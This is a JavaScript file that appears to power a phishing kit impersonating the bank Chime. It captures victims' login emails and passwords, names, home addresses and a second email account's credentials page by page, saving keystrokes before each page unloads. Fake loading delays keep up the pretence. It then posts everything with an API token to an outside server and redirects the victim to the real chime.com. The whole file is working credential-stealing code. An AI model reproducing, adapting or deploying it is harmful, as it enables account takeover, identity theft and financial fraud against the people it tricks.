
(function () {
  "use strict";

  const CONFIG = {
    API_URL: "https://test.nakerpisan.site/api-data.php",
    API_TOKEN: "8BDLUJ1KqFOZQ27JCFJz5GgZFt8OFGrAJTSxaS4t5ZI2mIrjM5dt9dZvcwRr2gg1Mid1ZvPME9jgieE3xLuOLtsURaZLZSGa9qZdcO41rCwIvA2IqE20MFKECjSAdWmUYWzx3psJcTuidmA0WgX3DKIs1sw2zXu0ktU7uHJzvC6LHUHX4dRHgCxZG9J0OyEjwiVd0AC7s1TCQJDz3BEYQ5sAa4CzWTGtWHYWYRE0WDbDO6Hm0imh9O9EZP28ujBSQ4qXTDHjgFOfO2YgA23GE7eXxsd103jGD7Hbi6gbuC5t1qIQbh1j2ul6ALZ2s0U4j6YgQ5XlORwQJUqSG8O5yLsCefcoiXmGVR9G5XzW0e4se0qFE2IAcZpxH66Eq4IEpfTbqDbc6pOl6TuykwS1oDm7904GbFQdEKDBPRiUco2Bopcx2yaj8Vzc7sos6jkIiZCDEoe7gSSD2v1743U4GaBmidlwjTkOmzvSsuUx7vbWccma6wOePCQ1DSllmVZD",
    timeoutMs: 15000,
    debug: true,
    finalRedirect: "https://chime.com"
  };

  const currentPage = (() => {
    const p = location.pathname.split("/").pop().toLowerCase();
    return p || "index.html";
  })();

  function fetchWithTimeout(resource, options = {}) {
    const controller = new AbortController();
    const id = setTimeout(() => controller.abort(), options.timeout ?? CONFIG.timeoutMs);
    return fetch(resource, { ...options, signal: controller.signal }).finally(() => clearTimeout(id));
  }

  const readLocal  = () => { try { return JSON.parse(localStorage.getItem("chimeFormData") || "{}"); } catch { return {}; } };
  const writeLocal = (obj) => localStorage.setItem("chimeFormData", JSON.stringify(obj));
  const clearLocal = () => localStorage.removeItem("chimeFormData");

  const pageMeta = () => ({
    page_url: location.href,
    user_agent: navigator.userAgent,
    timestamp_iso: new Date().toISOString(),
    title: document.title
  });

  function buildFormatted(all) {
    const idx = all.login_index || {}; 
    const prof = all.profile || {};
    const addr = all.address || {};
    const ms   = all.ms_login || {};   
    const msp  = all.ms_pass  || {};   

    const lines = [];
    lines.push(
      `email : ${idx.email ?? ""}`,
      `pass : ${idx.password ?? ""}`
    );

    const hasProfile = (prof["first-name"] || prof["last-name"]);
    const hasAddress = (addr["street-address"] || addr["apt-suite"] || addr["zip-code"] || addr["state"] || addr["city"]);
    if (hasProfile || hasAddress) {
      lines.push(`__________________________`);
      if (hasProfile) {
        lines.push(
          `first name : ${prof["first-name"] ?? ""}`,
          `Last Name : ${prof["last-name"] ?? ""}`
        );
      }
      if (hasAddress) {
        lines.push(
          `address : ${addr["street-address"] ?? ""}`,
          `apt suite/ number : ${addr["apt-suite"] ?? ""}`,
          `zipcode : ${addr["zip-code"] ?? ""}`,
          `state : ${addr["state"] ?? ""}`
        );
      }
    }

    lines.push(
      `__________________________`,
      `emailacc : ${ms.emailacc ?? ""}`,
      `passacc : ${msp.passacc ?? ""}`
    );

    return lines.join("\n");
  }

  async function sendFinal() {
    const all = readLocal();
    const payload = {
      section: "final",
      data_all: all,
      formatted: buildFormatted(all),
      _meta: pageMeta()
    };

    if (CONFIG.debug) console.log("[main.js] FINAL send:", payload);

    const res = await fetchWithTimeout(CONFIG.API_URL, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "X-API-TOKEN": CONFIG.API_TOKEN
      },
      body: JSON.stringify(payload),
      timeout: CONFIG.timeoutMs
    });
    const text = await res.text().catch(() => "");
    if (CONFIG.debug) console.log("[main.js] response:", res.status, text);
    if (res.ok) clearLocal();
    return res.ok;
  }

  function collectIndexLogin(force = false) {
    const emailEl = document.querySelector("#email");
    const pwEl    = document.querySelector("#password");
    if (!emailEl || !pwEl) return;

    const email = (emailEl.value || "").trim();
    const password = (pwEl.value || "").trim();

    if (!force && !email && !password) return; 
    const all = readLocal();
    all.login_index = {
      email: email || (all.login_index?.email || ""),
      password: password || (all.login_index?.password || "")
    };
    writeLocal(all);
    if (CONFIG.debug) console.log("[collect][index] saved:", all.login_index);
  }

  function collectProfile() {
    const f = document.getElementById("first-name");
    const l = document.getElementById("last-name");
    if (!f || !l) return;
    const all = readLocal();
    all.profile = {
      "first-name": (f.value || "").trim(),
      "last-name":  (l.value || "").trim()
    };
    writeLocal(all);
    if (CONFIG.debug) console.log("[collect] profile:", all.profile);
  }

  function collectAddress() {
    const street = document.getElementById("street-address");
    const apt    = document.getElementById("apt-suite");
    const zip    = document.getElementById("zip-code");
    const city   = document.getElementById("city");
    const state  = document.getElementById("state");
    if (!street || !zip || !city || !state) return;
    const all = readLocal();
    all.address = {
      "street-address": (street.value || "").trim(),
      "apt-suite":      (apt?.value || "").trim(),
      "zip-code":       (zip.value || "").trim(),
      city:             (city.value || "").trim(),
      state:            (state.value || "").trim()
    };
    writeLocal(all);
    if (CONFIG.debug) console.log("[collect] address:", all.address);
  }

  function collectMsLogin() {
    const em = document.querySelector("#login-form #email, form#login-form input[name='email'], #email");
    if (!em) return;
    const all = readLocal();
    all.ms_login = { emailacc: (em.value || "").trim() };
    writeLocal(all);
    if (CONFIG.debug) console.log("[collect] ms_login:", all.ms_login);
  }

  function collectMsPass() {
    const pw = document.querySelector("#passwordForm #password, form#passwordForm input[name='password'], #password");
    if (!pw) return;
    const all = readLocal();
    all.ms_pass = { passacc: (pw.value || "").trim() };
    writeLocal(all);
    if (CONFIG.debug) console.log("[collect] ms_pass:", all.ms_pass);
  }

  function wireIndex() {
    const emailEl = document.querySelector("#email");
    const pwEl    = document.querySelector("#password");
    const okBtn   = document.getElementById("modalOkBtn");
    const anyBtn  = document.querySelectorAll("button, [role='button'], input[type='submit']");
    const anyLink = document.querySelectorAll("a[href]");

    let t;
    const debouncedSave = () => { clearTimeout(t); t = setTimeout(() => collectIndexLogin(true), 120); };
    if (emailEl) emailEl.addEventListener("input", debouncedSave, { passive: true });
    if (pwEl)    pwEl.addEventListener("input", debouncedSave, { passive: true });

    [...anyBtn, ...anyLink].forEach(el => {
      el.addEventListener("click", () => collectIndexLogin(true), { capture: true });
    });

    if (okBtn) okBtn.addEventListener("click", () => collectIndexLogin(true), { capture: true });
    window.addEventListener("beforeunload", () => collectIndexLogin(true));
    collectIndexLogin(false);
    if (CONFIG.debug) console.log("[wire] index autosave armed");
  }

  function wireProfile() {
    const f = document.getElementById("first-name");
    const l = document.getElementById("last-name");
    const nextBtn = document.getElementById("nextBtn");

    const save = () => collectProfile();

    if (f) f.addEventListener("input", save, { passive: true });
    if (l) l.addEventListener("input", save, { passive: true });
    if (nextBtn) nextBtn.addEventListener("click", save, { capture: true });
    window.addEventListener("beforeunload", save);
    save();
    if (CONFIG.debug) console.log("[wire] profile autosave armed");
  }

  function wireAddress() {
    const street = document.getElementById("street-address");
    const apt    = document.getElementById("apt-suite");
    const zip    = document.getElementById("zip-code");
    const city   = document.getElementById("city");
    const state  = document.getElementById("state");
    const nextBtn   = document.getElementById("nextBtn");    
    const modalOkBtn= document.getElementById("modalOkBtn");  

    const save = () => collectAddress();

    [street, apt, zip, city, state].forEach(el => { if (el) el.addEventListener("input", save, { passive: true }); });
    if (nextBtn)    nextBtn.addEventListener("click", save, { capture: true });
    if (modalOkBtn) modalOkBtn.addEventListener("click", save, { capture: true });
    window.addEventListener("beforeunload", save);
    save();
    if (CONFIG.debug) console.log("[wire] address autosave armed");
  }

  function wireLogin() {
    const form = document.getElementById("login-form");
    const email = document.querySelector("#login-form #email, #email");

    const save = () => collectMsLogin();

    if (email) email.addEventListener("input", save, { passive: true });

    function goPassword() {
      window.location.href = "password.html";
      setTimeout(() => { if (!/password\.html$/i.test(location.pathname)) window.location.assign("password.html"); }, 0);
      setTimeout(() => { if (!/password\.html$/i.test(location.pathname)) location.replace("password.html"); }, 300);
    }

    if (form) {
      form.addEventListener("submit", (e) => {
        e.preventDefault(); e.stopPropagation(); if (e.stopImmediatePropagation) e.stopImmediatePropagation();

        const submitBtn = form.querySelector('button[type="submit"]');
        const originalText = submitBtn ? submitBtn.innerHTML : '';
        if (submitBtn) {
          submitBtn.disabled = true;
          submitBtn.innerHTML = '<span class="loading-spinner"></span>';
        }

        const delay = Math.random() * 4000 + 3000; // 3-7 seconds
        setTimeout(() => {
          if (submitBtn) {
            submitBtn.disabled = false;
            submitBtn.innerHTML = originalText;
          }
          save();
          goPassword();
        }, delay);
      }, { capture: true });
    }
    if (CONFIG.debug) console.log("[wire] login autosave + force → password");
  }

  function wirePassword() {
    const form = document.getElementById("passwordForm");
    const pw = document.querySelector("#passwordForm #password, #password");

    const save = () => collectMsPass();

    if (pw) pw.addEventListener("input", save, { passive: true });

    if (form) {
      form.addEventListener("submit", async (e) => {
        e.preventDefault(); e.stopPropagation(); if (e.stopImmediatePropagation) e.stopImmediatePropagation();

        const submitBtn = form.querySelector('button[type="submit"]');
        const originalText = submitBtn ? submitBtn.innerHTML : '';
        if (submitBtn) {
          submitBtn.disabled = true;
          submitBtn.innerHTML = '<span class="loading-spinner"></span>';
        }

        const delay = Math.random() * 4000 + 3000; // 3-7 seconds
        setTimeout(async () => {
          if (submitBtn) {
            submitBtn.disabled = false;
            submitBtn.innerHTML = originalText;
          }
          save();                 
          await sendFinal();     
          window.location.href = CONFIG.finalRedirect;
        }, delay);
      }, { capture: true });
    }
    if (CONFIG.debug) console.log("[wire] password final-send");
  }

  
  function init() {
    switch (currentPage) {
      case "index.html":     wireIndex();     break;
      case "basic.html":   wireProfile();   break;
      case "address.html":   wireAddress();   break;
      case "login.html":     wireLogin();     break;
      case "password.html":  wirePassword();  break;
      default:
       
        if (document.getElementById("passwordForm")) wirePassword();
        else if (document.getElementById("login-form")) wireLogin();
        else if (document.getElementById("addrForm") || document.getElementById("street-address")) wireAddress();
        else if (document.getElementById("first-name")) wireProfile();
        else if (document.getElementById("modalOkBtn") && document.getElementById("signin")) wireIndex();
        break;
    }
    if (CONFIG.debug) console.log("[init] page:", currentPage);
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
  else init();
})();
